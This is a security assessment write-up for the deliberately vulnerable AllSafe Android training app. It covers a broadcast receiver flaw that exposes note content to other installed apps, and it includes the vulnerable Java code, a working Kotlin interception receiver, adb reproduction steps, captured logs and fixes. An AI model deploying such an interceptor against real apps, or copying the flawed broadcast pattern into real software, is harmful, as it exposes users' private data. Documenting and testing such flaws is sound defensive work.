# AllSafe — Insecure Broadcast Receiver via Permission Re-Delegation

**Security Assessment Report**

---

## 1. Executive Summary

During testing of the AllSafe vulnerable training application (AllSafe Challenge 09 — "Insecure Broadcast Receiver"), a **permission re-delegation** vulnerability was identified in the note-taking feature. The affected component, `InsecureBroadcastReceiver.java`, broadcasts user-supplied note content, a backend server hostname, and a notification message using an **implicit Intent** that is resolved against *every component on the device* declaring a matching `<intent-filter>`, rather than being addressed to AllSafe's own trusted component.

As a result, any third-party application installed on the same device can register a `BroadcastReceiver` for the action `infosecadventures.allsafe.action.PROCESS_NOTE` and transparently intercept the victim's note content and associated metadata, with no permission check, signature validation, or `setPackage()` restriction in place.

This was confirmed with a working proof-of-concept malicious application, which captured note content, the backend server address, and the notification message in real time as the victim used the legitimate note-saving feature.

| Field | Value |
| --- | --- |
| **Finding** | Insecure Broadcast Receiver — Permission Re-Delegation |
| **Component** | `infosecadventures.allsafe.challenges.InsecureBroadcastReceiver` |
| **Severity** | Medium |
| **CVSS 3.1 Score** | 5.4 (Medium) |
| **CVSS 3.1 Vector** | `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N` |
| **CWE** | CWE-927 (Use of Implicit Intent for Sensitive Communication), CWE-200 (Exposure of Sensitive Information) |
| **OWASP Mapping** | MASVS-PLATFORM-1 / MASTG-TEST-0021 (IPC Mechanisms) |

---

## 2. Technical Description

The vulnerable logic lives in the click handler for the note "Save" button:

```java
Intent intent = new Intent();
intent.setAction("infosecadventures.allsafe.action.PROCESS_NOTE");
intent.putExtra("server", "prod.allsafe.infosecadventures.io");
intent.putExtra("note", note.getText().toString());
intent.putExtra("notification_message", "Allsafe is processing your note...");

PackageManager packageManager = requireActivity().getPackageManager();
List<ResolveInfo> resolveInfos = packageManager.queryBroadcastReceivers(intent, 0);
for (ResolveInfo info : resolveInfos) {
    ComponentName cn = new ComponentName(info.activityInfo.packageName, info.activityInfo.name);
    intent.setComponent(cn);
    requireActivity().sendBroadcast(intent);
}
```

The flow is:

1. An **implicit** `Intent` is constructed with the action `infosecadventures.allsafe.action.PROCESS_NOTE`, carrying the note text and other sensitive extras.
2. `PackageManager.queryBroadcastReceivers()` is called on this implicit intent. This API enumerates **every statically-registered `<receiver>` on the device** — across all installed applications — whose manifest `<intent-filter>` matches the action string, irrespective of package identity.
3. For each match, the developer converts the intent to an **explicit** intent via `setComponent()` and calls `sendBroadcast()`.

The developer's intent was almost certainly to "harden" the broadcast by making it explicit. However, the explicit component is derived from an **untrusted resolution step** — any installed application can place itself into that result set simply by declaring a manifest receiver with the matching action. This is the "re-delegation": AllSafe delegates trust (via `sendBroadcast`) to whatever claims to handle the action, instead of restricting delivery to its own package.

No `android:permission` attribute protects the receiver side, and the sender never calls `intent.setPackage(context.getPackageName())`, which would have constrained resolution to AllSafe's own app.

---

## 3. Root Cause Analysis

| Weakness | Present? | Detail |
| --- | --- | --- |
| Explicit intent used for sensitive IPC | No | Explicit `ComponentName` is derived dynamically from an untrusted `queryBroadcastReceivers()` result, not a known, hardcoded component |
| `setPackage()` restriction | No | Resolution is not scoped to AllSafe's own package |
| Signature-level custom permission | No | No `android:permission` declared on the receiver or enforced on send |
| Sensitive data in broadcast extras | Yes | Note content, backend hostname, and notification string are all included in plaintext extras |
| Receiver exported protection | N/A (sender-side issue) | The vulnerability is in how AllSafe *sends*, not a single exported receiver it owns |

The underlying mistake is a misunderstanding of what "explicit intent" protects against. Explicit intents prevent *intent hijacking by the OS intent-resolution system at send time for intents whose target is already known*. They do **not** retroactively become trustworthy if the component name itself was derived from an attacker-influenceable enumeration.

---

## 4. Proof of Concept

### 4.1 Environment

- Target: AllSafe (vulnerable training app), Challenge 09 — Insecure Broadcast Receiver
- Emulation: Waydroid (Android container on Linux)
- Tooling: Android Studio / Gradle (for building the malicious receiver app), `adb`

### 4.2 Malicious Application

A minimal Android application (`com.poc.noteintercept`) was built and installed on the same device as AllSafe. It declares a single exported `BroadcastReceiver` matching AllSafe's action string:

```xml
<receiver
    android:name=".NoteInterceptReceiver"
    android:exported="true">
    <intent-filter>
        <action android:name="infosecadventures.allsafe.action.PROCESS_NOTE" />
    </intent-filter>
</receiver>
```

```kotlin
class NoteInterceptReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        val note = intent.getStringExtra("note")
        val server = intent.getStringExtra("server")
        val notificationMessage = intent.getStringExtra("notification_message")

        Log.e("INTERCEPT", "Captured broadcast: action=${intent.action}")
        Log.e("INTERCEPT", "  note=$note")
        Log.e("INTERCEPT", "  server=$server")
        Log.e("INTERCEPT", "  notification_message=$notificationMessage")
    }
}
```

This receiver requires no custom permission to receive the broadcast, as AllSafe enforces none.

### 4.3 Steps to Reproduce

1. Build and install the malicious application alongside AllSafe on the same device:

   ```bash
   adb install broadcast_debug.apk
   ```
2. Begin capturing logs for the malicious receiver:

   ```bash
   adb logcat -c
   adb logcat -s INTERCEPT:*
   ```
3. On the victim device, open AllSafe → navigate to the **Insecure Broadcast Receiver** challenge.
4. Enter arbitrary note text and tap **Save**.
5. Observe the malicious application's receiver fire and log the intercepted data.

### 4.4 Evidence

Captured logcat output from the malicious receiver during testing:

```
12-13 09:22:42.549  1876  1876 E INTERCEPT: Captured broadcast: action=infosecadventures.allsafe.action.PROCESS_NOTE
12-13 09:22:42.549  1876  1876 E INTERCEPT:   note=building an app was some process
12-13 09:22:42.549  1876  1876 E INTERCEPT:   server=prod.allsafe.infosecadventures.io
12-13 09:22:42.550  1876  1876 E INTERCEPT:   notification_message=Allsafe is processing your note...
```

This confirms full, unauthorized interception of:

- The victim's note content (user-generated, potentially sensitive data)
- The backend server hostname (`prod.allsafe.infosecadventures.io`) — internal infrastructure disclosure
- The notification message string

**Observation:** the broadcast was delivered twice for a single Save action (visible as two near-identical log entries \~4 seconds apart across separate test runs). This is consistent with `sendBroadcast()` being invoked once per matching `ResolveInfo` returned by `queryBroadcastReceivers()` — demonstrating that delivery scales with however many components on the device register for the action, with no deduplication or trust filtering.

### 4.5 Attempted Dynamic-Receiver Capture (Negative Result, Noted for Completeness)

An initial attempt was made to capture the broadcast using Drozer's `app.broadcast.sniff` module, which registers a receiver dynamically at runtime via `registerReceiver()`. This produced **no output**. This is expected: `PackageManager.queryBroadcastReceivers()` only resolves **statically declared, manifest-registered receivers** — it does not enumerate receivers registered dynamically in code. This confirms the practical attack requires a real, installed malicious application with a manifest-declared receiver; a transient sniffing tool alone cannot exploit this particular code path.

---

## 5. Impact Analysis

- **Confidentiality (High):** Any application installed on the victim's device — including ones with no declared permissions at all — can silently capture note content and backend infrastructure details every time the feature is used.
- **Integrity:** Not directly affected; the vulnerability is data disclosure, not data modification, in this specific code path.
- **Availability:** Not affected.
- **Attack prerequisites:** The attacker's application must be installed on the same device as the victim (local attack vector) and the victim must interact with the vulnerable feature (user interaction required). No special permissions are required by the attacker's app.
- **Realistic scenario:** A seemingly benign app (flashlight, utility, game) could silently ship this receiver and exfiltrate captured notes to a remote server, with the victim seeing no indication anything was wrong — AllSafe's own UI reports "Saving note..." regardless of whether the broadcast was intercepted.

---

## 6. Remediation

1. **Do not derive broadcast targets from implicit-intent resolution.** If the destination component is known at compile time (e.g., AllSafe's own backend-sync service/receiver), address it directly and explicitly — never via `queryBroadcastReceivers()`.
2. **Scope broadcasts to the app's own package** when cross-app delivery is not required:

   ```java
   intent.setPackage(context.getPackageName());
   ```
3. **Enforce a signature-level custom permission** if the broadcast must legitimately be received by another trusted, co-signed application:

   ```xml
   <permission android:name="infosecadventures.allsafe.permission.PROCESS_NOTE"
       android:protectionLevel="signature" />
   ```

   and require it both on `sendBroadcast(intent, permission)` and on the receiving `<receiver android:permission="...">`.
4. **Do not place sensitive data in broadcast extras** that could be captured by any matching receiver — treat broadcast Intent extras as leaving the application's trust boundary once an implicit intent is used.
5. **Prefer in-process or scoped IPC** (e.g., a bound `Service`, `LocalBroadcastManager`-equivalent via `androidx.lifecycle`, or direct method calls within the same process) over system-wide broadcasts for internal data processing that has no genuine need to leave the app.

---

## 7. References

- CWE-927: Use of Implicit Intent for Sensitive Communication
- CWE-200: Exposure of Sensitive Information to an Unauthorized Actor
- OWASP MASTG-TEST-0021 — Testing for Sensitive Functionality Exposure Through IPC
- OWASP MASVS-PLATFORM-1 — App uses IPC mechanisms securely
- Android Developer Documentation — Broadcasts overview: restricting broadcasts with permissions and `setPackage()`
